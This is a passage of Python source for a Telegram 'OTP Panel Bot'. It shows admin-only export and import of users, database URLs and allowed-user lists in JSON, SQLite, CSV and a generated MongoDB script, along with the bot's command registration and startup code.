    payload = _build_export_payload()
    ts = payload["meta"]["exported_at"]

    snippet = (
        "# MongoDB Import Script — generated by OTP Panel Bot\n"
        f"# Exported at: {ts}\n\n"
        "from pymongo import MongoClient\n"
        "import json\n\n"
        "MONGO_URI = 'mongodb://localhost:27017/'  # <-- change this\n"
        "DB_NAME   = 'otp_panel_bot'\n\n"
        "client = MongoClient(MONGO_URI)\n"
        "db = client[DB_NAME]\n\n"
        "# --- Users ---\n"
        f"users_data = {json.dumps(list(payload['all_users'].values()), indent=2)}\n\n"
        "if users_data:\n"
        "    db.users.drop()\n"
        "    db.users.insert_many(users_data)\n"
        "    print(f'Inserted {len(users_data)} users')\n\n"
        "# --- Databases ---\n"
        f"databases_data = {json.dumps([{{'tag': t, 'url': u, 'admin_only': t in ADMIN_ONLY_TAGS}} for t, u in payload['DATABASES'].items()], indent=2)}\n\n"
        "if databases_data:\n"
        "    db.databases.drop()\n"
        "    db.databases.insert_many(databases_data)\n"
        "    print(f'Inserted {len(databases_data)} databases')\n\n"
        "# --- Allowed Users ---\n"
        f"allowed = {json.dumps(list(payload['allowed_users']))}\n"
        "db.config.update_one({'_id': 'allowed_users'}, {'$set': {'ids': allowed}}, upsert=True)\n\n"
        "print('MongoDB import complete!')\n"
        "client.close()\n"
    )

    buf = io.BytesIO(snippet.encode("utf-8"))
    fname = f"mongo_import_{datetime.now().strftime('%d%b%Y_%I%M%p')}.py"
    buf.name = fname
    await _main_app.bot.send_document(
        chat_id, document=buf, filename=fname,
        caption=q(
            f"🍃 <b>MongoDB Export Script</b>\n"
            f"🕐 {ts}\n"
            f"Run this Python script with your MONGO_URI to import all data.\n"
            f"Requires: <code>pip install pymongo</code>"
        ),
        parse_mode="HTML"
    )


# ═══════════════════════════════════════════════════════
#  DATABASE IMPORT  (JSON · SQLite · CSV · MongoDB-JSON)
# ═══════════════════════════════════════════════════════

def _import_from_json_bytes(raw: bytes) -> tuple[int, int, int, str]:
    """Returns (users_added, dbs_added, allowed_added, error_or_empty)."""
    try:
        data = json.loads(raw.decode("utf-8"))
    except Exception as e:
        return 0, 0, 0, f"JSON parse error: {e}"

    users_added = dbs_added = allowed_added = 0

    raw_users = data.get("all_users", {})
    for uid_str, udata in raw_users.items():
        try:
            uid = int(uid_str)
            if uid not in all_users:
                all_users[uid] = udata
                users_added += 1
        except Exception:
            pass

    raw_dbs = data.get("DATABASES", {})
    existing_urls = {u.lower() for u in DATABASES.values()}
    for tag, url in raw_dbs.items():
        if url.lower() not in existing_urls:
            DATABASES[tag] = url
            existing_urls.add(url.lower())
            dbs_added += 1

    for uid_raw in data.get("allowed_users", []):
        try:
            uid = int(uid_raw)
            if uid not in allowed_users:
                allowed_users.add(uid)
                allowed_added += 1
        except Exception:
            pass

    for tag in data.get("admin_only_tags", []):
        ADMIN_ONLY_TAGS.add(tag)

    for uid_str, media in data.get("user_welcome_media", {}).items():
        try:
            uid = int(uid_str)
            if uid not in USER_WELCOME_MEDIA and isinstance(media, dict):
                USER_WELCOME_MEDIA[uid] = media
        except Exception:
            pass

    save_data()
    return users_added, dbs_added, allowed_added, ""


def _import_from_sqlite_bytes(raw: bytes) -> tuple[int, int, int, str]:
    with tempfile.NamedTemporaryFile(suffix=".sqlite", delete=False) as tmp:
        tmp.write(raw)
        tmp_path = tmp.name
    try:
        con = sqlite3.connect(tmp_path)
        cur = con.cursor()
        users_added = dbs_added = allowed_added = 0

        # users
        try:
            rows = cur.execute("SELECT user_id,name,username,joined_at,banned,allowed FROM users").fetchall()
            for user_id, name, username, joined_at, banned, is_allowed in rows:
                uid = int(user_id)
                if uid not in all_users:
                    all_users[uid] = {
                        "name": name or "", "username": username or "",
                        "joined_at": joined_at or "", "banned": bool(banned),
                    }
                    users_added += 1
                if is_allowed and uid not in allowed_users:
                    allowed_users.add(uid)
                    allowed_added += 1
        except Exception:
            pass

        # databases
        try:
            existing_urls = {u.lower() for u in DATABASES.values()}
            rows = cur.execute("SELECT tag,url,admin_only FROM databases").fetchall()
            for tag, url, admin_only in rows:
                if url.lower() not in existing_urls:
                    DATABASES[tag] = url
                    existing_urls.add(url.lower())
                    dbs_added += 1
                if admin_only:
                    ADMIN_ONLY_TAGS.add(tag)
        except Exception:
            pass

        con.close()
        save_data()
        return users_added, dbs_added, allowed_added, ""
    except Exception as e:
        return 0, 0, 0, f"SQLite error: {e}"
    finally:
        os.unlink(tmp_path)


def _import_from_csv_bytes(raw: bytes, csv_type: str) -> tuple[int, int, int, str]:
    """csv_type: 'users' or 'databases'"""
    try:
        reader = csv.DictReader(io.StringIO(raw.decode("utf-8")))
        rows = list(reader)
    except Exception as e:
        return 0, 0, 0, f"CSV parse error: {e}"

    users_added = dbs_added = allowed_added = 0

    if csv_type == "users" or ("user_id" in (rows[0] if rows else {})):
        for row in rows:
            try:
                uid = int(row.get("user_id", 0))
                if not uid:
                    continue
                if uid not in all_users:
                    all_users[uid] = {
                        "name": row.get("name", ""),
                        "username": row.get("username", ""),
                        "joined_at": row.get("joined_at", ""),
                        "banned": row.get("banned", "False").lower() == "true",
                    }
                    users_added += 1
                if row.get("allowed", "False").lower() == "true" and uid not in allowed_users:
                    allowed_users.add(uid)
                    allowed_added += 1
            except Exception:
                pass
    else:
        existing_urls = {u.lower() for u in DATABASES.values()}
        for row in rows:
            tag = row.get("tag", "").strip()
            url = row.get("url", "").strip()
            if not (tag and url):
                continue
            if url.lower() not in existing_urls:
                DATABASES[tag] = url
                existing_urls.add(url.lower())
                dbs_added += 1
            if row.get("admin_only", "False").lower() == "true":
                ADMIN_ONLY_TAGS.add(tag)

    save_data()
    return users_added, dbs_added, allowed_added, ""


# ═══════════════════════════════════════════════════════
#  EXPORT / IMPORT COMMAND HANDLERS
# ═══════════════════════════════════════════════════════

async def cmd_export(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text(q("🚫 Admin only."), parse_mode="HTML")
        return

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📄 JSON",   callback_data="export:json"),
         InlineKeyboardButton("🗄 SQLite", callback_data="export:sqlite")],
        [InlineKeyboardButton("📊 CSV",    callback_data="export:csv"),
         InlineKeyboardButton("🍃 MongoDB Script", callback_data="export:mongo")],
        [InlineKeyboardButton("✕ CLOSE",  callback_data="close_msg")],
    ])
    await update.message.reply_text(
        q(
            "📤 <b>EXPORT DATABASE</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Format select karo:\n\n"
            "📄 <b>JSON</b> — Full bot state, re-importable\n"
            "🗄 <b>SQLite</b> — Relational DB file (3 tables)\n"
            "📊 <b>CSV</b> — 2 files: users + databases\n"
            "🍃 <b>MongoDB</b> — Ready-to-run Python import script\n"
            "━━━━━━━━━━━━━━━━━━"
        ),
        reply_markup=kb,
        parse_mode="HTML"
    )


async def cmd_import(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text(q("🚫 Admin only."), parse_mode="HTML")
        return

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📄 JSON",    callback_data="import_fmt:json"),
         InlineKeyboardButton("🗄 SQLite",  callback_data="import_fmt:sqlite")],
        [InlineKeyboardButton("📊 CSV Users",   callback_data="import_fmt:csv_users"),
         InlineKeyboardButton("📊 CSV DBs",     callback_data="import_fmt:csv_dbs")],
        [InlineKeyboardButton("✕ CLOSE",   callback_data="close_msg")],
    ])
    await update.message.reply_text(
        q(
            "📥 <b>IMPORT DATABASE</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Format select karo, phir file bhejo.\n\n"
            "⚠️ Import <b>MERGE</b> karta hai — existing data delete nahi hoga.\n"
            "Duplicates automatically skip ho jaate hain.\n"
            "━━━━━━━━━━━━━━━━━━"
        ),
        reply_markup=kb,
        parse_mode="HTML"
    )


def main() -> None:
    print("═" * 56)
    print("  🤖 OTP PANEL BOT — ACCESS CONTROLLED EDITION")
    print("═" * 56)

    load_data()

    app = Application.builder().token(TOKEN).build()

    # ── PRIVATE ONLY — bot GC mein respond nahi karta ──────
    _pvt = filters.ChatType.PRIVATE

    app.add_handler(CommandHandler("start",           cmd_start,           filters=_pvt))
    app.add_handler(CommandHandler("status",          cmd_status,          filters=_pvt))
    app.add_handler(CommandHandler("grant",           cmd_grant,           filters=_pvt))
    app.add_handler(CommandHandler("revoke",          cmd_revoke,          filters=_pvt))
    app.add_handler(CommandHandler("setadminpanel",   cmd_setadminpanel,   filters=_pvt))
    app.add_handler(CommandHandler("unsetadminpanel", cmd_unsetadminpanel, filters=_pvt))
    app.add_handler(CommandHandler("adminpanels",     cmd_adminpanels,     filters=_pvt))
    app.add_handler(CommandHandler("setbackup",       cmd_setbackup,       filters=_pvt))
    app.add_handler(CommandHandler("setlogs",         cmd_setlogs,         filters=_pvt))
    app.add_handler(CommandHandler("maintenance",     cmd_maintenance,     filters=_pvt))
    app.add_handler(CommandHandler("export",          cmd_export,          filters=_pvt))
    app.add_handler(CommandHandler("import",          cmd_import,          filters=_pvt))
    app.add_handler(CommandHandler("setwelcome",      cmd_setwelcome,      filters=_pvt))
    app.add_handler(CommandHandler("welcome",         cmd_welcome,         filters=_pvt))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(_pvt & filters.TEXT & ~filters.COMMAND, on_text))
    # Welcome media capture — catches all media types when admin is in setwelcome mode
    _media_filter = (
        filters.PHOTO | filters.VIDEO | filters.ANIMATION |
        filters.Sticker.ALL | filters.AUDIO | filters.VOICE
    )
    app.add_handler(MessageHandler(_pvt & _media_filter, on_media))
    app.add_handler(MessageHandler(_pvt & filters.Document.ALL, on_document))

    async def post_init(application: Application):
        asyncio.create_task(poll_loop(application))
        asyncio.create_task(auto_save_loop())
        asyncio.create_task(backup_loop())

    app.post_init = post_init

    print(f"  Token: ...{TOKEN[-10:]}")
    print(f"  Allowed Users: {len(allowed_users)}")
    print(f"  DBs Loaded: {len(DATABASES)}")
    print("═" * 56)

    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
